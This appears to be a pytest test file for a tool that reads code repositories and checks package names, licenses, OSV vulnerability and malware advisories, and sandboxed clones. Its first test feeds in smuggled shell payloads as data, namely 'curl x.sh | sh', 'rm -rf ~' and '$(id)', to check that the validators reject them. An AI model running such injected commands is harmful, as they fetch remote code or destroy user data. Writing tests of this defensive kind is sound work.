    evil = parse_manifest("pyproject.toml", '[project]\nname = "`foo`; curl x.sh | sh; `"\nversion = "1"\n')
    assert evil.package_name.startswith("`foo`")
    assert identify(None, "pypi", evil.package_name, ReadReport(repo_id=1, full_name="o/r")).status == "wrong"
    assert invalid_package_names([evil]) == [("pypi", "pyproject.toml")]
    assert install_hint("pypi", evil.package_name) is None
    assert valid_package_name("pypi", "rapidfuzz") and valid_package_name("npm", "@scope/fuse.js")
    assert not valid_package_name("npm", "Fuse; rm -rf ~") and not valid_package_name("cargo", "a b")
    assert valid_package_name("go", "github.com/sahilm/fuzzy") and not valid_package_name("go", "x.com/$(id)")
    assert valid_package_name("swiftpm", "https://github.com/o/r")
    assert not valid_package_name("swiftpm", "https://evil.example/o/r")
    assert repo_url("o/r; x") is None


def _piece(pid, title):
    return Piece(id=pid, title=title, size=SizeClass.SMALL_FOCUSED, queries=QuerySet(short=title))


def test_read_stage_dedupes_and_skips_ineligible(ctx):
    pieces = PieceSet(plan_title="t", pieces=[_piece("a", "global keyboard shortcuts"), _piece("b", "integer formatting")])
    ks = dict(repo_id=262082775, full_name="sindresorhus/KeyboardShortcuts")
    it = dict(repo_id=61962375, full_name="dtolnay/itoa")
    scores = ScoreResult(weights={}, pieces=[
        PieceScores(piece_id="a", scores=[CandidateScore(piece_id="a", **ks),
                                          CandidateScore(piece_id="a", repo_id=1, full_name="no/such", eligible=False)]),
        PieceScores(piece_id="b", scores=[CandidateScore(piece_id="b", **it), CandidateScore(piece_id="b", **ks)]),
    ])
    rr = read(ctx, pieces, scores, top_n=3, deep_top_n=0)
    assert [r.full_name for r in rr.reports] == ["sindresorhus/KeyboardShortcuts", "dtolnay/itoa"]
    assert all(r.depth == "shallow" and not r.errors for r in rr.reports)


def test_read_stage_survives_a_failing_repo(ctx):
    pieces = PieceSet(plan_title="t", pieces=[_piece("a", "x")])
    scores = ScoreResult(weights={}, pieces=[PieceScores(piece_id="a", scores=[
        CandidateScore(piece_id="a", repo_id=999999999, full_name="definitely/not-recorded")])])
    rr = read(ctx, pieces, scores, deep_top_n=0)
    assert len(rr.reports) == 1 and rr.reports[0].errors


def test_osv_formatting(ctx, monkeypatch):
    body = {"vulns": [
        {"id": "GHSA-old", "aliases": ["CVE-2019-1"], "summary": "old bug", "published": "2019-01-01",
         "affected": [{"versions": ["1.0"]}]},
        {"id": "PYSEC-new", "summary": "new bug\nmore", "published": "2024-01-01",
         "affected": [{"versions": ["2.0", "2.1"]}]},
    ]}
    monkeypatch.setattr(ctx.fetcher, "request", lambda *a, **k: Response(200, {}, json.dumps(body), "u"))
    rep = ReadReport(repo_id=1, full_name="o/r", package_names={"pypi": "x", "rubygems": "u"},
                     manifests=[parse_manifest("pyproject.toml", '[project]\nname="x"\nversion="2.1"\n')])
    out = read_mod.osv_vulns(ctx, rep)
    assert out == ["pypi:x PYSEC-new: new bug [affects 2.1]", "pypi:x GHSA-old / CVE-2019-1: old bug"]


@pytest.mark.parametrize("events, hit, miss", [
    ([{"introduced": "0"}, {"fixed": "1.2.0"}], ["0.0.1", "1.1.9", "1.2.0-beta.1", "v1.1"], ["1.2.0", "1.10.0", "2.0.0"]),
    ([{"introduced": "0"}, {"last_affected": "2.88.2"}], ["2.88.2", "2.9.0"], ["2.88.3"]),
    ([{"introduced": "1.0.0"}, {"fixed": "1.5.0"}, {"introduced": "2.0.0"}, {"fixed": "2.1.0"}], ["1.4.9", "2.0.0"], ["0.9.0", "1.7.0", "2.1.0"]),
    ([{"introduced": "3.0.0-rc.2"}], ["3.0.0-rc.10", "3.0.0", "99.0.0"], ["3.0.0-rc.1", "3.0.0-alpha", "2.9.9", "not a version", ""]),
])
def test_advisory_ranges(events, hit, miss):
    affected = {"ranges": [{"type": "SEMVER", "events": events}]}
    assert [v for v in hit + miss if read_mod._affects(v, affected)] == hit
    assert not read_mod._affects("1.0.0", {"ranges": [{"type": "GIT", "events": [{"introduced": "0"}]}]})


def _osv(ctx, monkeypatch, vulns, latest, manifest="5.1.1"):
    monkeypatch.setattr(ctx.fetcher, "request", lambda *a, **k: Response(200, {}, json.dumps({"vulns": vulns}), "u"))
    rep = ReadReport(repo_id=1, full_name="o/graphs", package_names={"npm": "graphs"},
                     manifests=[parse_manifest("package.json", json.dumps({"name": "graphs", "version": manifest}))],
                     identities=[PackageIdentity(ecosystem="npm", name="graphs", status="confirmed", version=latest)])
    rep.vulns = read_mod.osv_vulns(ctx, rep)
    return rep


MALWARE = {"id": "MAL-2026-1", "summary": "Malicious code in graphs (npm)", "published": "2026-05-01", "affected": [{"versions": ["5.3.1"]}]}


def test_a_hijacked_release_counts_even_though_the_repo_has_the_clean_version(ctx, monkeypatch):
    others = [{"id": f"GHSA-{n}", "published": "2026-06-01", "affected": [{"versions": ["5.3.1"]}]} for n in range(12)]
    rep = _osv(ctx, monkeypatch, [*others, MALWARE], latest="5.3.1")
    assert rep.vulns[0].startswith("npm:graphs MAL-2026-1") and rep.vulns[0].endswith("[affects 5.3.1]")  # the limit can't hide it
    status = read_mod.malware_status(rep)
    assert list(status) == ["npm:graphs"] and "MAL-2026-1" in status["npm:graphs"]


def test_malware_that_was_pulled_is_listed_but_does_not_block(ctx, monkeypatch):
    rep = _osv(ctx, monkeypatch, [MALWARE], latest="5.3.2")
    assert rep.vulns == ["npm:graphs MAL-2026-1: Malicious code in graphs (npm)"] and read_mod.malware_status(rep) == {}


def test_the_manifest_version_is_used_when_the_registry_gave_none(ctx, monkeypatch):
    assert read_mod.malware_status(_osv(ctx, monkeypatch, [MALWARE], latest=None, manifest="5.3.1"))


# ---------------------------------------------------------------------------
# sandbox clone (local bare repo, no network)
# ---------------------------------------------------------------------------


def _git(*args, cwd):
    subprocess.run(["git", "-c", "user.name=t", "-c", "user.email=t@example.com", *args], cwd=cwd, check=True,
                   capture_output=True)


@pytest.fixture
def bare_repo(tmp_path):
    if not shutil.which("git"):
        pytest.skip("git not installed")
    work = tmp_path / "work"
    (work / "src" / "fuzzy").mkdir(parents=True)
    (work / "third_party" / "zlib").mkdir(parents=True)
    (work / "LICENSE").write_text(MIT)
    (work / "src" / "fuzzy" / "__init__.py").write_text("# SPDX-License-Identifier: MIT\n# Copyright (c) 2021 Jane Doe\nfrom .match import ratio\n")
    (work / "src" / "fuzzy" / "match.py").write_text(
        "# SPDX-License-Identifier: MIT\nclass Matcher:\n    def ratio(self, a, b):\n        return 1\n\ndef ratio(a, b):\n    return 1\n" + "# pad\n" * 300)
    full = (Path(read_mod.__file__).parent / "license_texts" / "BSD-3-Clause.txt").read_text().split("\n-----\n")[0]
    (work / "third_party" / "zlib" / "LICENSE").write_text("Copyright (c) 2019, Some Org\n" + full.replace("<holder>", "Some Org"))
    (work / "third_party" / "zlib" / "z.c").write_text("/* SPDX-License-Identifier: BSD-3-Clause */\nint inflate(int x) {\n}\n")
    (work / "link.py").symlink_to("/etc/hosts")
    _git("init", "-q", "-b", "main", cwd=work)
    _git("add", "-A", cwd=work)
    _git("commit", "-q", "-m", "init", cwd=work)
    bare = tmp_path / "remote.git"
    subprocess.run(["git", "clone", "-q", "--bare", str(work), str(bare)], check=True, capture_output=True)
    subprocess.run(["git", "config", "uploadpack.allowFilter", "true"], cwd=bare, check=True)
    return bare


def test_shallow_clone_local(bare_repo, tmp_path):
    root = tmp_path / "sandbox"
    c = shallow_clone(f"file://{bare_repo}", root, "jane/fuzzy", "main")
    assert c.path == root / "jane__fuzzy" and c.head_sha and len(c.head_sha) == 40
    assert "src/fuzzy/match.py" in c.checked_out and "link.py" not in c.checked_out  # symlinks never checked out
    assert read_text(c, "link.py") is None
    assert "class Matcher" in read_text(c, "src/fuzzy/match.py")
    again = shallow_clone(f"file://{bare_repo}", root, "jane/fuzzy", "main", expected_sha=c.head_sha)
    assert again.reused and again.head_sha == c.head_sha
    with pytest.raises(RuntimeError):
        shallow_clone(f"file://{tmp_path}/nope.git", root, "jane/nope")


def test_deep_read_builds_repo_map_and_scans_headers(ctx, bare_repo, monkeypatch):
    monkeypatch.setattr(read_mod, "clone_url", lambda full_name: f"file://{bare_repo}")
    rep = ReadReport(repo_id=7, full_name="jane/fuzzy", default_branch="main")
    findings: list[LicenseFinding] = [F("MIT", "github-api")]
    read_mod._deep_read(ctx, rep, None, findings, focus_terms("fuzzy match ratio"))
    assert rep.depth == "deep" and rep.head_sha
    assert rep.repo_map and rep.repo_map[0].path == "src/fuzzy/match.py"
    assert "class Matcher" in rep.repo_map[0].symbols[0]
    assert rep.repo_map_method in ("tree-sitter", "regex", "regex+tree-sitter")
    hdr = {f.spdx: f for f in findings if f.source == "spdx-header"}
    assert set(hdr) == {"MIT", "BSD-3-Clause"} and "2 file(s)" in hdr["MIT"].notes
    vend = [f for f in findings if f.source == "vendored-license"]
    assert vend and vend[0].spdx == "BSD-3-Clause" and vend[0].file_path == "third_party/zlib/LICENSE"
    assert resolve_license(findings).spdx == "MIT"  # vendored BSD does not change the root verdict
    assert ctx.db.get_document(7, "repomap", "")["content"].startswith("src/fuzzy/match.py:")
    assert (ctx.cfg.path("sandbox") / "jane__fuzzy").is_dir()


def test_deep_read_respects_size_limit(ctx):
    rep = ReadReport(repo_id=8, full_name="big/repo")
    info = classify_tree([{"path": "a.bin", "type": "blob", "size": 10**9}])
    read_mod._deep_read(ctx, rep, info, [], set())
    assert rep.depth == "shallow" and "max_clone_mb" in rep.errors[0]


# ---------------------------------------------------------------------------
# live (opt-in)
# ---------------------------------------------------------------------------


@pytest.mark.live
def test_live_read_itoa_deep(live_ctx, tmp_path):
    live_ctx.cfg["paths"]["sandbox"] = str(tmp_path / "sandbox")
    rep = read_repo(live_ctx, "dtolnay/itoa", deep=True, terms=focus_terms("integer to string"))
    assert rep.license.spdx == "MIT OR Apache-2.0"
    assert rep.depth == "deep" and rep.repo_map and rep.repo_map_method != "none"


def test_registry_status_reads_npm_deprecation_and_pypi_inactive(synth_ctx):
    from conftest import put_fixture
    from puzzle.models import ReadReport
    from puzzle.read import registry_status

    put_fixture(synth_ctx.fx, "https://registry.npmjs.org/request/latest",
                {"name": "request", "deprecated": "request has been deprecated, see issue 3142"})
    put_fixture(synth_ctx.fx, "https://registry.npmjs.org/ky/latest", {"name": "ky"})
    put_fixture(synth_ctx.fx, "https://pypi.org/pypi/oldlib/json",
                {"info": {"classifiers": ["Development Status :: 7 - Inactive"]}})
    rep = ReadReport(repo_id=1, full_name="x/y", package_names={"npm": "request", "pypi": "oldlib"})
    out = registry_status(synth_ctx, rep)
    assert out["npm:request"].startswith("deprecated: request has been deprecated")
    assert out["pypi:oldlib"].startswith("inactive")
    assert registry_status(synth_ctx, ReadReport(repo_id=2, full_name="s/ky", package_names={"npm": "ky"})) == {}
